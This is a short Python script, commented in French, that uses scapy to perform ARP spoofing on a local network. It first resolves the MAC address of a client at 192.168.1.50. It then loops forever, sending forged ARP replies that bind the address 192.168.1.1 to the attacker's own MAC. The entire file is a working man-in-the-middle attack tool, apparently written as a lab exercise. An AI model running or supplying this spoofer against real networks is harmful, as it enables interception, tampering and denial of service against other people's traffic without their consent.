from scapy.all import *
import time
from getmac import get_mac_address as gma


#Récupération de l'adresse mac du client
arp_request = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst = "192.168.1.50") #Encapsulé dans une couche ethernet pour la diffusion de la requête
answer = srp(arp_request, timeout=2)[0]

client_mac = answer[0][1][ARP].hwsrc
own_mac_address = gma()


while True:
    poison_packet = Ether(dst=client_mac) / ARP(op = 2, hwsrc = own_mac_address, psrc = "192.168.1.1", hwdst = client_mac, pdst = "192.168.1.50") #L'adresse IP du serveur, mais l'adresse MAC de la machine scapy
    sendp(poison_packet) #Sendp n'encapsule pas automatiquement en Ether(), contrairement à send
    time.sleep(1) #Interval cours, aucun intéret à un interval plus long